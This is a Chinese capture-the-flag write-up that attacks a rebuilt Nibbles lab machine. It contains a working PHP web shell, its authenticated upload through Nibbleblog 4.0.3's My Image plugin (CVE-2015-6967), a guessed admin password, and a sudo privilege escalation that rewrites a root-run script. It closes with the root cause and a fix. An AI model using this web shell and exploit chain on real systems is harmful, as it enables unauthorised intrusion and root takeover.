# System Monitor — Writeup

## 目标

从公开博客服务开始，取得 `nibbler` 用户的命令执行，再调查主机维护归档和 sudo 规则，验证 root 执行的维护脚本是否可以被低权限用户修改，最终取得 root 权限。

本题从全新靶机实例开始。不能假设已经有 `nibbler` Shell 或已经展开的维护归档。

## 1. 发现 Web 应用

扫描目标主机的 TCP 服务：

~~~bash
$ nmap -sC -sV -oN system-monitor.nmap <TARGET_IP>
~~~

检查 HTTP 首页的原始 HTML：

~~~bash
$ curl -i http://<TARGET_IP>/
~~~

首页显示简单的欢迎信息，源码注释中则指向 `/nibbleblog/`。访问该目录并查看公开版本文件：

~~~bash
$ curl -fsS http://<TARGET_IP>/nibbleblog/README | head -n 8
====== Nibbleblog ======
Version: v4.0.3
Codename: Coffee
Release date: 2014-04-01
~~~

当前运行的是 Nibbleblog 4.0.3。

当前重建的 CMS 会生成指向 `nibbles.trytopwn.test` 的绝对链接。若使用浏览器访问，发现页面链接跳转到该主机名时，将目标 IP 加入本地 hosts：

~~~bash
$ TARGET_IP='<TARGET_IP>'
$ printf '%s nibbles.trytopwn.test\\n' "$TARGET_IP" | sudo tee -a /etc/hosts
~~~

## 2. 识别管理员账户并取得初始访问

应用公开的用户资料可以确认管理员账户名：

~~~bash
$ curl -fsS http://<TARGET_IP>/nibbleblog/content/private/users.xml | grep -o 'username="[^"]*"'
username="admin"
~~~

站点配置中包含 `Nibbles` 站点名称和 `nibbles@nibbles.local` 通知邮箱。这些内容不是明文凭据，但为管理员口令提供了上下文线索。原题使用弱口令 `nibbles`；这是一次人工猜测，不是从配置文件中读取的密码。用户资料还包含登录失败/黑名单相关信息，因此不应采用暴力破解。

登录管理后台：

~~~bash
$ curl -i -c cookies.txt -b cookies.txt \
  --data-urlencode 'username=admin' \
  --data-urlencode 'password=nibbles' \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=user&action=login'
~~~

在 Plugins 页面找到并启用 `My Image`，再通过 Configure 页面使用真实插件上传处理器取得 PHP 命令执行。

创建 PHP 命令入口：

~~~bash
$ cat > shell.php <<'PHP'
<?php
if (isset($_GET['cmd'])) {
    passthru($_GET['cmd']);
}
PHP
~~~

上传请求：

~~~bash
$ curl -i -b cookies.txt \
  -F 'plugin=my_image' \
  -F 'image=@shell.php;filename=proof.php;type=application/octet-stream' \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=plugins&action=config&plugin=my_image'
~~~

请求不提交 `image_resize` 字段，避免触发插件的图片缩放处理。Nibbleblog 4.0.3 的上传处理器会把 `image` 字段中 `.php` 扩展名的文件保存为 `content/private/plugins/my_image/image.php`。

确认当前命令执行身份：

~~~bash
$ curl --get --data-urlencode 'cmd=id -un; id -u' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
nibbler
1001
~~~

现在已经取得 `nibbler` 用户的命令执行能力。后续维护任务和 sudo 检查都在这个实际操作系统账户的上下文中进行。

## 3. 找到维护归档

先检查用户 home 目录：

~~~bash
$ curl --get --data-urlencode 'cmd=ls -la /home/nibbler' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

目录中有 `personal.zip`。归档包含维护脚本，但全新实例尚未展开归档。执行解压并检查文件：

~~~bash
$ curl --get --data-urlencode \
  'cmd=cd /home/nibbler && unzip -oq personal.zip && ls -l personal/stuff/monitor.sh' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

`monitor.sh` 位于 `personal/stuff/` 目录，由 `nibbler` 所有。文件所有者具有写权限，因此当前用户可以修改脚本内容。

## 4. 检查 sudo 授权

查看当前账户允许执行的命令：

~~~bash
$ curl --get --data-urlencode 'cmd=sudo -n -l' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

关键规则为：

~~~text
(root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
~~~

这条规则表示 `nibbler` 可以不输入密码，以 root 身份执行指定脚本。它限制了可执行文件的路径，但没有确保该脚本由 root 所有或禁止 `nibbler` 修改。

因此，sudoers 的命令白名单并没有形成有效的权限边界：普通用户可以先改变脚本内容，再让 sudo 以 root 身份执行改变后的内容。

## 5. 修改脚本并取得 root

将维护脚本内容替换为一组明确的验证命令：

~~~bash
$ curl --get --data-urlencode \
  "cmd=printf '%s\\n' '#!/bin/sh' '/usr/bin/id > /tmp/nibbles-root-proof' '/bin/cat /root/root.txt > /tmp/nibbles-root-flag' '/bin/chmod 0644 /tmp/nibbles-root-flag' > /home/nibbler/personal/stuff/monitor.sh" \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

通过被允许的 sudo 命令执行脚本：

~~~bash
$ curl --get --data-urlencode \
  'cmd=sudo -n /home/nibbler/personal/stuff/monitor.sh && cat /tmp/nibbles-root-proof && cat /tmp/nibbles-root-flag' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
uid=0(root) gid=0(root) groups=0(root)
~~~

`id` 输出证明脚本中的命令以 root 身份执行。`/tmp/nibbles-root-flag` 的内容就是需要提交的 Root Flag。

## 漏洞根因与修复

这里的权限提升不是因为 sudo 允许 `nibbler` 执行任意命令，而是因为 sudo 允许执行一个由 `nibbler` 控制的脚本。

sudoers 只限制了命令路径。只要脚本文件或它的父目录仍允许低权限用户写入，用户就能把自己的命令放进 root 将执行的文件中。

正确修复方式是让脚本和所有父目录均由 root 所有，并移除普通用户的写权限；维护程序应只实现必要的固定操作，不应把可由低权限用户修改的脚本直接交给 sudo 执行。

## 当前重建边界

当前 Lab 使用真实 Nibbleblog 4.0.3 上传处理器和系统 sudo 执行路径。容器使用 Alpine 3.15 与 PHP 7.4，和原题 Ubuntu 环境不同。原题未公开的 `personal.zip` 内容是根据公开攻击链重建的普通维护脚本归档；sudo 规则、文件所有权、写权限和 UID 0 执行均由当前容器实际实现。

## 参考资料

- Nibbleblog 上游源码：`[admin/controllers/plugins/config.bit](https://github.com/dignajar/nibbleblog/blob/6fe138276e82ed604bb35a960327a4ac0b485097/admin/controllers/plugins/config.bit)`。
- CVE-2015-6967：`[NVD 漏洞记录](https://nvd.nist.gov/vuln/detail/CVE-2015-6967)`。
- 0xdf：`[HTB: Nibbles](https://0xdf.gitlab.io/2018/06/30/htb-nibbles.html)`。
- cornfield：`[HTB: Nibbles](https://cornfield.sh/htb-nibbles/)`。
